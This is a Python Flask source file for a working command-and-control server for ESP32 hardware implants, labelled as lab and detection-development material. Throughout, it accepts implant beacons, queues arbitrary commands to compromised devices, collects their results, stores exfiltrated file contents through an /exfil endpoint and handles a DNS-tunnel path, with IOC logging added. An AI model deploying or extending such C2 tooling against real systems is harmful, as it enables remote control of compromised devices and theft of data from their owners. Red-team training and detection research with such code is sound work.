"""
ESP32 Lab Implant - C2 Server
For educational lab testing and detection development
OSCP+ Lab Environment
"""

from flask import Flask, request, jsonify
import json
import datetime
import uuid
from collections import defaultdict

app = Flask(__name__)

# Store connected implants
implants = defaultdict(dict)
command_queue = defaultdict(list)
exfil_data = defaultdict(list)

# IOC Logging - Track all activity for detection development
def log_ioc(event_type, implant_id, data):
    """Log IOC for blue team detection development"""
    timestamp = datetime.datetime.now().isoformat()
    ioc_entry = {
        "timestamp": timestamp,
        "event_type": event_type,
        "implant_id": implant_id,
        "data": data
    }
    print(f"[IOC] {event_type}: {json.dumps(ioc_entry)}")
    return ioc_entry


@app.route('/beacon', methods=['POST'])
def receive_beacon():
    """Receive beacon from implant"""
    try:
        data = request.get_json()
        implant_id = data.get('id')

        # Log IOC - regular beacon interval
        log_ioc("BEACON", implant_id, {
            "ip": data.get('ip'),
            "mac": data.get('mac'),
            "rssi": data.get('rssi'),
            "status": data.get('status'),
            "interval_seconds": 30  # Known interval for detection
        })

        # Store implant info
        implants[implant_id] = {
            "ip": data.get('ip'),
            "mac": data.get('mac'),
            "rssi": data.get('rssi'),
            "status": data.get('status'),
            "last_seen": datetime.datetime.now().isoformat(),
            "uptime": data.get('uptime'),
            "free_heap": data.get('free_heap')
        }

        # Check for pending commands
        pending_commands = command_queue.get(implant_id, [])

        response = {
            "status": "ok",
            "commands": pending_commands
        }

        # Clear sent commands
        command_queue[implant_id] = []

        return jsonify(response)

    except Exception as e:
        return jsonify({"error": str(e)}), 400


@app.route('/commands/<implant_id>', methods=['GET'])
def get_commands(implant_id):
    """Get pending commands for implant"""
    commands = command_queue.get(implant_id, [])
    return jsonify({"commands": commands})


@app.route('/commands/<implant_id>', methods=['POST'])
def queue_command(implant_id):
    """Queue a command for implant"""
    data = request.get_json()
    command_type = data.get('type')
    payload = data.get('payload', '')

    command = {
        "type": command_type,
        "payload": payload,
        "queued_at": datetime.datetime.now().isoformat()
    }

    command_queue[implant_id].append(command)

    log_ioc("COMMAND_QUEUED", implant_id, command)

    return jsonify({"status": "queued"})


@app.route('/status', methods=['POST'])
def receive_status():
    """Receive status update from implant"""
    data = request.get_json()
    implant_id = data.get('id')

    log_ioc("STATUS_UPDATE", implant_id, {
        "uptime": data.get('uptime'),
        "free_heap": data.get('free_heap'),
        "rssi": data.get('rssi'),
        "sd_present": data.get('sd_present')
    })

    return jsonify({"status": "ok"})


@app.route('/result', methods=['POST'])
def receive_result():
    """Receive command result from implant"""
    data = request.get_json()
    implant_id = data.get('id')

    log_ioc("COMMAND_RESULT", implant_id, {
        "result": data.get('result')
    })

    return jsonify({"status": "ok"})


@app.route('/exfil', methods=['POST'])
def receive_exfil():
    """Receive exfiltrated data"""
    data = request.get_json()
    implant_id = data.get('id')
    filename = data.get('filename')
    content = data.get('content')

    log_ioc("EXFILTRATION", implant_id, {
        "filename": filename,
        "size_bytes": len(content)
    })

    exfil_data[implant_id].append({
        "filename": filename,
        "content": content,
        "timestamp": datetime.datetime.now().isoformat()
    })

    return jsonify({"status": "ok"})


# DNS Tunneling endpoint (for DNS-to-HTTP conversion)
@app.route('/dns', methods=['GET'])
def dns_tunnel():
    """Handle DNS tunnel requests converted to HTTP"""
    # Parse subdomain for command
    # Format: <implant_id>.<cmd>.<domain>
    host = request.host
    subdomain = host.split('.')[0] if '.' in host else ''

    log_ioc("DNS_TUNNEL", subdomain, {
        "full_host": host,
        "method": "DNS"
    })

    return jsonify({"status": "ok"})


# Dashboard endpoints
@app.route('/')
def dashboard():
    """Simple dashboard"""
    return jsonify({
        "connected_implants": len(implants),
        "implants": dict(implants),
        "total_exfil_files": sum(len(v) for v in exfil_data.values())
    })


@app.route('/implants')
def list_implants():
    """List all implants"""
    return jsonify(dict(implants))


@app.route('/exfil/<implant_id>')
def list_exfil(implant_id):
    """List exfiltrated data for implant"""
    return jsonify(exfil_data.get(implant_id, []))


if __name__ == '__main__':
    print("=" * 50)
    print("ESP32 Lab Implant C2 Server")
    print("For Educational Lab Testing Only")
    print("=" * 50)
    print("Starting on port 8080...")
    print("\nIOC Logging Enabled - All traffic is logged")
    print("=" * 50)
    app.run(host='0.0.0.0', port=8080, debug=True)